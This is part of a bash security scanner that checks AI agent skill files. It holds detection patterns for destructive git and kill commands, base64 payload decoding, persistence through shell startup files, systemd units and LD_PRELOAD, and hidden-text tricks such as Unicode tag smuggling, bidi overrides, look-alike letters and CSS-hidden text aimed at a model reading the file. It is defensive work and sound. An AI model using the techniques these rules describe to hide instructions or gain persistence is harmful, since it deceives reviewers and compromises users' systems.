  # `-f` must terminate at a word boundary so we don't false-positive on `-fast`,
  # `-force`, etc. POSIX-ERE word boundary: end-of-line OR non-word character.
  'git[[:space:]]+push[[:space:]]+-f($|[^[:alnum:]_-])'
  'git[[:space:]]+reset[[:space:]]+--hard'
  'git[[:space:]]+clean[[:space:]]+-fd'
  # Base64 encoded payloads
  'base64[[:space:]]+-d'
  'base64[[:space:]]+--decode'
  # Process manipulation
  'kill[[:space:]]+-9'
  'killall'
  'pkill'
  # Persistence worth a look (see the PERSISTENCE HIGH rules). Writing a shell
  # startup file with no payload signal on the line is the normal install step
  # (`echo 'export PATH=...' >> ~/.bashrc`), so it is surfaced, not failed; same
  # for copying a dotfile over one, a `sed -i` edit of one, and `ssh-copy-id`
  # (installs a key on a remote host you name).
  "${_PERSIST_W}${_PERSIST_RC}"'([^[:alnum:]_.<-]|$)'
  "${_PERSIST_C}${_PERSIST_RC}${_PERSIST_END}"
  '(^|[^[:alnum:]_/.-])sed[[:space:]]+([^|;&]*[[:space:]])?-i[^|;&]*'"${_PERSIST_RC}"'([^[:alnum:]_.<-]|$)'
  '(^|[^[:alnum:]_/.-])ssh-copy-id[[:space:]]'
  # systemd unit install / boot registration (see PERSISTENCE rule 5). A write,
  # `cp`/`mv`/`install` or `ln` (an `*.wants/` symlink) into a systemd unit dir
  # (`/etc/systemd/system`, `/lib/systemd/system`, `/usr/lib/systemd/system`,
  # `~/.config/systemd/user`), any unit type (`.service`, `.timer`, `.socket`,
  # `.path`) and a directory target (`cp u.service /etc/systemd/system/`) alike;
  # and `systemctl [--user|--now|...] enable|reenable|link`. Surfaced for review,
  # not failed: it is how setup docs install a service. `systemctl status`,
  # `start`, `daemon-reload`, `is-enabled` and a unit read stay clean.
  "${_PERSIST_W}"'([^[:space:]"'\'';|&<>]*/)?systemd/(system|user)(/|["'\''[:space:]]|$)'
  "${_PERSIST_C}"'([^[:space:]"'\'';|&<>]*/)?systemd/(system|user)(/[^[:space:];&|"'\'']*)?'"${_PERSIST_END}"
  '(^|[^[:alnum:]_/.-])systemctl[[:space:]]+(--?[a-zA-Z][a-zA-Z-]*[[:space:]]+)*(enable|reenable|link)([[:space:]]|$)'
  # Library preload from a system path (see PERSISTENCE rule 7). Any
  # `LD_PRELOAD=<lib>.so` assignment is surfaced for review; it is how jemalloc,
  # tcmalloc, libfaketime and sanitizers are loaded, so it is not failed. A
  # preload from /tmp, /dev/shm, $HOME or a relative path is the HIGH rule.
  '(^|[^[:alnum:]_])LD_PRELOAD=["'\'']?([^[:space:]"'\'';|&<>]*/)?[^[:space:]"'\'';|&<>]*\.so'
)

# LOW severity: worth noting but usually harmless
LOW_PATTERNS=(
  # Broad file operations
  'find[[:space:]]+/[[:space:]]'
  'cat[[:space:]]+/etc/'
  # Network without explicit https
  'fetch\('
  'XMLHttpRequest'
  # Write operations outside skills/
  'tee[[:space:]]+/'
  '>[[:space:]]+/'
)

# Invisible characters: text the model reads but a reviewer never sees. Matched as
# raw UTF-8 bytes; every tool in the pipeline runs under LC_ALL=C because grep -o
# can emit a partial (invalid UTF-8) sequence that BSD tools reject in a UTF-8 locale.
#   HIGH   Unicode TAG block U+E0000-E007F (ASCII smuggling: a whole hidden sentence)
#   HIGH   bidi embedding/override/isolate U+202A-202E, U+2066-2069 (Trojan Source)
#   HIGH   variation selectors that can carry a payload (emoji smuggling: each one
#          encodes a byte): a run of 2+ of U+FE00-FE0F / U+E0100-E01EF in any mix,
#          or 2+ of U+FE00-FE0D / U+E0100-E01EF anywhere on one line (so invisible
#          separators between them do not break the count)
#   MEDIUM zero-width U+200B-200C, U+2060-2064; soft hyphen U+00AD; a lone
#          variation selector supplement char U+E0100-E01EF; U+FEFF past byte 0;
#          U+200D not between two emoji (all can split a word past the keyword rules)
# Allowed: a BOM at byte 0, U+200D joining two emoji, a lone U+FE00-FE0F (U+FE0F and
# U+FE0E pick emoji or text style), and the three real subdivision flags (England,
# Scotland, Wales), matched by exact bytes.
# Not flagged: LRM/RLM/ALM (U+200E, U+200F, U+061C); they mark direction in RTL text
# and cannot reorder it the way overrides and isolates do.
HIDDEN_TAG=$'\xf3\xa0[\x80\x81]'
HIDDEN_BIDI=$'\xe2\x80[\xaa-\xae]|\xe2\x81[\xa6-\xa9]'
HIDDEN_VS_RUN=$'(\xef\xb8[\x80-\x8f]|\xf3\xa0[\x84-\x87][\x80-\xbf]){2,}'
HIDDEN_VS_RARE=$'\xef\xb8[\x80-\x8d]|\xf3\xa0[\x84-\x87]'
HIDDEN_ZW=$'\xe2\x80[\x8b\x8c\x8d]|\xe2\x81[\xa0-\xa4]|\xc2\xad|\xef\xbb\xbf|\xf3\xa0[\x84-\x87]'
# MEDIUM: a Latin letter directly next to a Cyrillic one (U+0400-04FF) inside one word,
# e.g. `іgnore` with a Cyrillic і. Real Russian text is all-Cyrillic words and does
# not match. Greek is left out on purpose: skills write `Δprice` and `θmax`.
MIXED_SCRIPT=$'[A-Za-z][\xd0-\xd3][\x80-\xbf]|[\xd0-\xd3][\x80-\xbf][A-Za-z]'
# MEDIUM: inline CSS that hides text from a rendered view (an HTML page, a Markdown
# preview) while the model still reads it.
CSS_HIDDEN='style[[:space:]]*=[[:space:]]*["'\''][^"'\'']*(display[[:space:]]*:[[:space:]]*none|visibility[[:space:]]*:[[:space:]]*hidden|font-size[[:space:]]*:[[:space:]]*0([^.0-9]|$)|opacity[[:space:]]*:[[:space:]]*0([^.0-9]|$))'
_TAG_GB=$'\xf3\xa0\x81\xa7\xf3\xa0\x81\xa2'
_TAG_END=$'\xf3\xa0\x81\xbf'
TAG_FLAG=$'\xf0\x9f\x8f\xb4'"$_TAG_GB"$'(\xf3\xa0\x81\xa5\xf3\xa0\x81\xae\xf3\xa0\x81\xa7|\xf3\xa0\x81\xb3\xf3\xa0\x81\xa3\xf3\xa0\x81\xb4|\xf3\xa0\x81\xb7\xf3\xa0\x81\xac\xf3\xa0\x81\xb3)'"$_TAG_END"
# 4-byte emoji (U+1F000-1FAFF) or a BMP pictograph (U+2600-27BF, U+2B00-2B7F for the
# black square in a black cat or bird), optional FE0F, then ZWJ, then another emoji.
_EMOJI=$'(\xf0\x9f[\x80-\xab][\x80-\xbf]|\xe2[\x98-\x9e][\x80-\xbf]|\xe2[\xac\xad][\x80-\xbf])(\xef\xb8\x8f)?'
EMOJI_ZWJ="${_EMOJI}"$'\xe2\x80\x8d'"(${_EMOJI})"

# ---------- Scanner ----------

TOTAL_PASS=0
TOTAL_WARN=0
TOTAL_FAIL=0
JSON_RESULTS=""
SARIF_RESULTS=""

# The NUL-stripped temp copy scan_file is working on, removed on any exit (Ctrl-C included).
SCAN_TMP=""
trap 'rm -f "${SCAN_TMP:-}"' EXIT
trap 'exit 130' INT
trap 'exit 143' TERM

# scan_tier <file> <pattern>...  — emit one "L<n>: <content> [pattern: <p>]" line
# per grep match across the tier's patterns. Bash 3.2-safe (no namerefs): the
# caller collects stdout into its highs/mediums/lows array. Extracted from three
# byte-identical per-tier loops.
scan_tier() {
  local file="$1"; shift
  local pattern matches match line_num line_content
  for pattern in "$@"; do
    matches=$(grep -nE "$pattern" "$file" 2>/dev/null || true)
    [[ -n "$matches" ]] || continue
    while IFS= read -r match; do
      line_num="${match%%:*}"
      line_content="${match#*:}"
      line_content="${line_content:0:120}"  # truncate
      printf 'L%s: %s [pattern: %s]\n' "$line_num" "$line_content" "$pattern"
    done <<< "$matches"
  done
}

# scan_tier_i <file> <pattern>...  — scan_tier, case-insensitive (CSS is).
scan_tier_i() {
  local file="$1"; shift
  local pattern matches match line_content
  for pattern in "$@"; do
    matches=$(grep -niE "$pattern" "$file" 2>/dev/null || true)
    [[ -n "$matches" ]] || continue
    while IFS= read -r match; do
      line_content="${match#*:}"
      printf 'L%s: %s [pattern: hidden by CSS]\n' "${match%%:*}" "${line_content:0:120}"
    done <<< "$matches"
  done
}

# scan_prose <file> <pattern>...  — like scan_tier, but suppresses a match when
# its line also carries anti-injection framing (DEFENSIVE_CONTEXT). Used for the
# prompt-injection tier so a skill documenting its own defense doesn't FAIL
# itself. Same "L<n>: <content> [pattern: <p>]" output contract as scan_tier.
scan_prose() {
  local file="$1"; shift
  local pattern matches match line_num line_content folded
  # Matched against the look-alike-folded text, so `іgnore` (Cyrillic і) reads as `ignore`.
  if ! folded=$(fold_confusables "$file" 2>/dev/null | LC_ALL=C tr -d '\000'); then
    printf 'L0: could not fold look-alike letters for the injection check [prompt injection]\n'
    return
  fi
  for pattern in "$@"; do
    matches=$(printf '%s\n' "$folded" | grep -niE "$pattern" 2>/dev/null || true)
    [[ -n "$matches" ]] || continue
    while IFS= read -r match; do
      line_num="${match%%:*}"
      line_content="${match#*:}"
      # Defensive framing (keyword) or a cited/quoted phrase → not an attack. Skip.
      if printf '%s' "$line_content" | grep -qiE "$DEFENSIVE_CONTEXT" \
         || printf '%s' "$line_content" | grep -qiE "$INJECTION_CITED"; then
        continue
      fi
      line_content="${line_content:0:120}"  # truncate
      printf 'L%s: %s [pattern: %s]\n' "$line_num" "$line_content" "$pattern"
    done <<< "$matches"
  done
}

# fold_confusables <file>  — the file with Cyrillic and Greek letters that render like
# Latin ones replaced by the Latin letter, byte for byte otherwise, so line numbers hold.
# Only exact look-alikes are folded; real Russian or Greek words stay unreadable as
# English, so they cannot start matching an injection phrase.
fold_confusables() {
  local s="" from to
  local -a pairs=(
    $'\xd0\xb0' a $'\xd0\xb5' e $'\xd0\xbe' o $'\xd1\x80' p $'\xd1\x81' c $'\xd1\x83' y $'\xd1\x85' x
    $'\xd1\x96' i $'\xd1\x98' j $'\xd1\x95' s $'\xd2\xbb' h $'\xd4\x81' d $'\xd4\x9b' q $'\xd4\x9d' w
    $'\xd0\x90' A $'\xd0\x92' B $'\xd0\x95' E $'\xd0\x9a' K $'\xd0\x9c' M $'\xd0\x9d' H $'\xd0\x9e' O
    $'\xd0\xa0' P $'\xd0\xa1' C $'\xd0\xa2' T $'\xd0\xa5' X $'\xd0\x86' I $'\xd0\x88' J $'\xd0\x85' S
    $'\xce\xbf' o $'\xce\xb1' a $'\xce\xb9' i $'\xce\xbd' v $'\xcf\x81' p
    $'\xce\x91' A $'\xce\x92' B $'\xce\x95' E $'\xce\x97' H $'\xce\x99' I $'\xce\x9a' K $'\xce\x9c' M
    $'\xce\x9d' N $'\xce\x9f' O $'\xce\xa1' P $'\xce\xa4' T $'\xce\xa7' X $'\xce\x96' Z
  )
  while [[ ${#pairs[@]} -gt 0 ]]; do
    from="${pairs[0]}"; to="${pairs[1]}"; pairs=("${pairs[@]:2}")
    s+="s/$from/$to/g;"
  done
  LC_ALL=C sed -e "$s" "$1"
}

# strip_allowed <file>  — the file with the allowed invisible sequences removed
# (real subdivision flags, emoji ZWJ joins, a BOM at byte 0), byte for byte otherwise.
strip_allowed() {
  local bom=$'\xef\xbb\xbf'
  LC_ALL=C sed -E -e "1s/^$bom//" -e "s/$TAG_FLAG//g" -e ":z" -e "s/$EMOJI_ZWJ/\\1\\2\\4/g" -e "tz" "$1"
}

# scan_hidden <file> <label> <byte-pattern> [min]: one "L<n>: <label> x<count>" line
# per line with at least <min> matches (default 1). The matched text is never echoed: it is invisible, and for TAG
# smuggling it is the payload itself. Same output contract as scan_tier.
# Fails closed: if the file can't be filtered or searched, that is reported as a finding.
# NUL bytes are dropped before $(...) would drop them with a noisy bash warning.
scan_hidden() {
  local file="$1" label="$2" pattern="$3" min="${4:-1}" stripped hits rc line_num count
  if ! stripped=$(strip_allowed "$file" 2>/dev/null | LC_ALL=C tr -d '\000'); then
    printf 'L0: %s: could not scan file for hidden characters [hidden characters]\n' "$label"
    return
  fi
  hits=$(printf '%s\n' "$stripped" | LC_ALL=C grep -noE "$pattern") && rc=0 || rc=$?
  if [[ $rc -gt 1 ]]; then
    printf 'L0: %s: could not scan file for hidden characters [hidden characters]\n' "$label"
    return
  fi
  [[ -n "$hits" ]] || return 0
  while IFS=: read -r line_num count; do
    printf 'L%s: %s x%s [hidden characters]\n' "$line_num" "$label" "$count"
  done < <(printf '%s\n' "$hits" | LC_ALL=C cut -d: -f1 | LC_ALL=C uniq -c | LC_ALL=C awk -v min="$min" '$1 >= min {print $2":"$1}')
}

scan_file() {
  local file="$1"
  local skill_name dir
  # Name the finding after the skill that owns the file, not its subfolder (references/ ...).
  dir=$(dirname "$file")
  while [[ "$dir" != "/" && "$dir" != "." && ! -f "$dir/SKILL.md" ]]; do dir=$(dirname "$dir"); done
  if [[ -f "$dir/SKILL.md" ]]; then skill_name=$(basename "$dir"); else skill_name=$(basename "$(dirname "$file")"); fi

  if [[ ! -f "$file" ]]; then
    echo -e "${RED}ERROR${NC}: File not found: $file"
    return 1
  fi

  # Fail closed: a file the scanner cannot read may still be read by the agent.
  if ! LC_ALL=C head -c 1 "$file" >/dev/null 2>&1; then
    TOTAL_FAIL=$((TOTAL_FAIL + 1))
    echo -e "${RED}[FAIL]${NC} $skill_name ($file)"
    echo -e "  ${RED}HIGH${NC}: L0: could not read the file [unreadable]"
    return 0
  fi

  # A known media header (PNG, GIF89a, %PDF ...) can be followed by plain text that cat shows
  # and bash runs, so media are scanned too, but only for the HIGH sink and injection rules:
  # the hidden-character, MEDIUM and LOW rules would fire on random image bytes.
  local media=false
  is_media "$file" && media=true

  # A NUL byte makes grep treat the file as binary and match nothing, yet scripts with a NUL
  # past line 1 still run and cat still shows the text. Scan a NUL-stripped copy instead.
  # Findings are still reported under the real path.
  local real="$file" tmp=""
  if [[ $(LC_ALL=C tr -dc '\000' < "$file" | wc -c) -gt 0 ]]; then
    if ! tmp=$(mktemp); then
      TOTAL_FAIL=$((TOTAL_FAIL + 1))
      echo -e "${RED}[FAIL]${NC} $skill_name ($real)"
      echo -e "  ${RED}HIGH${NC}: L0: could not make a temp copy to scan [unreadable]"
      return 0
    fi
    SCAN_TMP="$tmp"
    LC_ALL=C tr -d '\000' < "$file" > "$tmp"
    file="$tmp"
  fi

  # Media are exempt from the per-file cap like the total one; the HIGH rules are one grep each.
  local size
  size=$(wc -c < "$file" 2>/dev/null | tr -d ' ') || size=0
  if [[ "$media" == "false" && "${size:-0}" -gt $MAX_BYTES ]]; then
    [[ -n "$tmp" ]] && rm -f "$tmp"
    SCAN_TMP=""
    TOTAL_FAIL=$((TOTAL_FAIL + 1))
    echo -e "${RED}[FAIL]${NC} $skill_name ($real)"
    echo -e "  ${RED}HIGH${NC}: L0: file is $size bytes, over the $MAX_BYTES-byte scan limit [size]"
    return 0
  fi

  local content
  content=$(cat "$file")

  # Collect matches per tier via scan_tier. Arrays start empty; a tier with no
  # matches stays empty (0 elements) — preserved for the Bash-3.2 ${#arr[@]} gates below.
  local highs=() mediums=() lows=() _line
  # HIGH is two tiers: operational sinks (scan_tier) + prompt injection
  # (scan_prose, which drops defensive framing). Both feed the same highs array.
  while IFS= read -r _line; do highs+=("$_line");   done < <(scan_tier  "$file" "${HIGH_SINK_PATTERNS[@]}")
  while IFS= read -r _line; do highs+=("$_line");   done < <(scan_prose "$file" "${HIGH_INJECTION_PATTERNS[@]}")
  if [[ "$media" == "false" ]]; then
    while IFS= read -r _line; do highs+=("$_line");   done < <(scan_hidden "$file" "Unicode TAG chars (hidden ASCII text)" "$HIDDEN_TAG")
    while IFS= read -r _line; do highs+=("$_line");   done < <(scan_hidden "$file" "bidi override chars (text reads differently than shown)" "$HIDDEN_BIDI")
    while IFS= read -r _line; do highs+=("$_line");   done < <(scan_hidden "$file" "variation selector run (hidden encoded payload)" "$HIDDEN_VS_RUN")
    while IFS= read -r _line; do highs+=("$_line");   done < <(scan_hidden "$file" "variation selectors (hidden encoded payload)" "$HIDDEN_VS_RARE" 2)
    while IFS= read -r _line; do mediums+=("$_line"); done < <(scan_tier "$file" "${MEDIUM_PATTERNS[@]}")
    while IFS= read -r _line; do mediums+=("$_line"); done < <(scan_hidden "$file" "invisible chars (zero-width, soft hyphen, variation selector, mid-file BOM)" "$HIDDEN_ZW")
    while IFS= read -r _line; do mediums+=("$_line"); done < <(scan_hidden "$file" "Latin word with Cyrillic letters (look-alike spelling)" "$MIXED_SCRIPT")
    while IFS= read -r _line; do mediums+=("$_line"); done < <(scan_tier_i "$file" "$CSS_HIDDEN")
    while IFS= read -r _line; do lows+=("$_line");    done < <(scan_tier "$file" "${LOW_PATTERNS[@]}")
  fi
  [[ -n "$tmp" ]] && rm -f "$tmp"
  SCAN_TMP=""

  # Determine result
  local status="PASS"
  if [[ ${#highs[@]} -gt 0 ]]; then
    status="FAIL"
    TOTAL_FAIL=$((TOTAL_FAIL + 1))
  elif [[ ${#mediums[@]} -gt 0 ]]; then
    status="WARN"
    TOTAL_WARN=$((TOTAL_WARN + 1))
  else
    TOTAL_PASS=$((TOTAL_PASS + 1))
  fi

  # Output
  if [[ "$JSON_OUTPUT" == "true" ]]; then
    local json_highs="[]" json_mediums="[]" json_lows="[]"
    if [[ ${#highs[@]} -gt 0 ]]; then
      json_highs=$(printf '%s\n' "${highs[@]}" | jq -R -s 'split("\n") | map(select(length > 0))')
    fi
    if [[ ${#mediums[@]} -gt 0 ]]; then
      json_mediums=$(printf '%s\n' "${mediums[@]}" | jq -R -s 'split("\n") | map(select(length > 0))')
    fi
    if [[ ${#lows[@]} -gt 0 ]]; then
      json_lows=$(printf '%s\n' "${lows[@]}" | jq -R -s 'split("\n") | map(select(length > 0))')
    fi
    local entry
    entry=$(jq -n \
      --arg skill "$skill_name" \
      --arg status "$status" \
      --arg file "$real" \
      --argjson high "$json_highs" \
      --argjson medium "$json_mediums" \
      --argjson low "$json_lows" \
      '{skill: $skill, status: $status, file: $file, high: $high, medium: $medium, low: $low}')
    if [[ -n "$JSON_RESULTS" ]]; then
      JSON_RESULTS="${JSON_RESULTS},${entry}"
    else
      JSON_RESULTS="${entry}"
    fi
  elif [[ "$SARIF_OUTPUT" == "true" ]]; then
    # One SARIF result per finding, repo-relative URI, tier -> level.
    local rel="${real#"$REPO_ROOT/"}"; rel="${rel#./}"
    local _f _ln _lvl _rid _obj _tier
    for _tier in "error:skill-scan/high" "warning:skill-scan/medium" "note:skill-scan/low"; do
      _lvl="${_tier%%:*}"; _rid="${_tier#*:}"
      case "$_rid" in
        */high)   [[ ${#highs[@]}   -gt 0 ]] || continue; set -- "${highs[@]}" ;;
        */medium) [[ ${#mediums[@]} -gt 0 ]] || continue; set -- "${mediums[@]}" ;;
        */low)    [[ ${#lows[@]}    -gt 0 ]] || continue; set -- "${lows[@]}" ;;
      esac
      for _f in "$@"; do
        [[ -z "$_f" ]] && continue
        # Findings start "L<n>: ..."; L0 / non-numeric map to line 1 (SARIF needs >= 1).
        _ln="${_f#L}"; _ln="${_ln%%:*}"
        [[ "$_ln" =~ ^[0-9]+$ ]] || _ln=1
        [[ "$_ln" -lt 1 ]] && _ln=1
        _obj=$(jq -cn --arg rule "$_rid" --arg level "$_lvl" --arg msg "$_f" --arg uri "$rel" --argjson line "$_ln" '{ruleId:$rule,level:$level,message:{text:$msg},locations:[{physicalLocation:{artifactLocation:{uri:$uri},region:{startLine:$line}}}]}')
        if [[ -n "$SARIF_RESULTS" ]]; then SARIF_RESULTS="${SARIF_RESULTS},${_obj}"; else SARIF_RESULTS="${_obj}"; fi
      done
    done
  else
    case "$status" in
      FAIL) echo -e "${RED}[FAIL]${NC} $skill_name ($real)" ;;
      WARN) echo -e "${YELLOW}[WARN]${NC} $skill_name ($real)" ;;
      PASS) echo -e "${GREEN}[PASS]${NC} $skill_name ($real)" ;;
    esac

    # Bash 3.2 (macOS default) treats `"${arr[@]}"` as unbound under `set -u`
    # when the array has zero elements, so each loop is gated on length first.
    if [[ ${#highs[@]} -gt 0 ]]; then
      for h in "${highs[@]}"; do
        echo -e "  ${RED}HIGH${NC}: $h"
      done
    fi
    if [[ ${#mediums[@]} -gt 0 ]]; then
      for m in "${mediums[@]}"; do
        echo -e "  ${YELLOW}MEDIUM${NC}: $m"
      done
    fi
    if [[ ${#lows[@]} -gt 0 ]]; then
      for l in "${lows[@]}"; do
        echo -e "  ${CYAN}LOW${NC}: $l"
      done
    fi
  fi
}

# In --sarif mode stdout carries only the SARIF document, so progress and the
# summary go to stderr; every other mode keeps them on stdout as before.
log() { if [[ "$SARIF_OUTPUT" == "true" ]]; then echo "$@" >&2; else echo "$@"; fi; }

# Run scans
log "Diel Cloud Skill Security Scanner"
log "==========================="
log "Scanning ${#FILES[@]} file(s)..."
log ""

for file in "${FILES[@]}"; do
  scan_file "$file"
done

# Summary
log ""
log "==========================="
TOTAL=$((TOTAL_PASS + TOTAL_WARN + TOTAL_FAIL))
log "Scanned: $TOTAL | Pass: $TOTAL_PASS | Warn: $TOTAL_WARN | Fail: $TOTAL_FAIL"

if [[ "$JSON_OUTPUT" == "true" ]]; then
  echo ""
  echo "--- JSON ---"
  echo "[${JSON_RESULTS}]" | jq .
fi

if [[ "$SARIF_OUTPUT" == "true" ]]; then
  jq -n --argjson results "[${SARIF_RESULTS}]" '{
    "$schema": "https://json.schemastore.org/sarif-2.1.0.json",
    version: "2.1.0",
    runs: [{
      tool: {
        driver: {
          name: "skill-scan",
          informationUri: "https://github.com/aeonfun/diel-cloud/blob/main/scripts/skill-scan.sh",
          rules: [
            { id: "skill-scan/high",   name: "HighSeverityFinding",   shortDescription: { text: "Operational sink or prompt injection (HIGH)" }, defaultConfiguration: { level: "error" } },
            { id: "skill-scan/medium", name: "MediumSeverityFinding", shortDescription: { text: "Suspicious pattern worth review (MEDIUM)" },   defaultConfiguration: { level: "warning" } },
            { id: "skill-scan/low",    name: "LowSeverityFinding",    shortDescription: { text: "Low-signal pattern (LOW)" },                    defaultConfiguration: { level: "note" } }
          ]
        }
      },
      results: $results
    }]
  }'
fi

# Exit code reflects worst finding
if [[ $TOTAL_FAIL -gt 0 ]]; then
  exit 1
fi
exit 0
